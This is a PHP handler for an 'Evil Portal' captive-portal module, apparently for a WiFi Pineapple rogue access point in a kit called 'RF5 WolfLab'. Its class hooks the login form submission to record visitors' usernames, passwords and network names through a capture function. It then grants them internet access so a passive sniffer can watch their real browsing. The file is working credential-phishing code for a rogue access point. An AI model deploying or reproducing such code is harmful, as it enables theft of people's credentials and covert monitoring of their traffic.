<?php
/**
 * RF5 WolfLab - OPTIONAL Evil Portal module handler (internet pass-through path).
 *
 * Use this ONLY if you want the module to authorize the client for internet
 * after login (so the passive sniffer can see real browsing). The module's PHP
 * base-class API is NOT officially documented and varies by firmware/module
 * version, so VERIFY on the device: the base class name (`Portal`), the method
 * that runs on submit (`handleAuthorization`), and the class name the module
 * expects (often `MyPortal`). If in doubt, use capture.php instead — it needs
 * none of this.
 *
 * The form in index.php must POST to the module (change its action to "" and add
 * a hidden field the module expects, e.g. <input type="hidden" name="target"
 * value="authorize">), per your module version's docs.
 */

$__wolf_lib = null;
foreach (array('/root/wolflab/lib/sheep.php', __DIR__ . '/../../lib/sheep.php') as $__p) {
    if (is_file($__p)) { $__wolf_lib = $__p; break; }
}
if ($__wolf_lib) { require_once $__wolf_lib; }

if (class_exists('Portal')) {
    class MyPortal extends Portal
    {
        /** Runs when the visitor submits the login form. */
        public function handleAuthorization()
        {
            if (function_exists('wolf_capture')) {
                wolf_capture(array(
                    'username' => isset($_POST['username']) ? $_POST['username'] : '',
                    'password' => isset($_POST['password']) ? $_POST['password'] : '',
                    'ssid'     => isset($_POST['ssid']) ? $_POST['ssid'] : '',
                    'source'   => 'portal',
                ));
            }
            // Grant the client access (and internet, if the Pineapple has an uplink).
            parent::handleAuthorization();
        }
    }
}
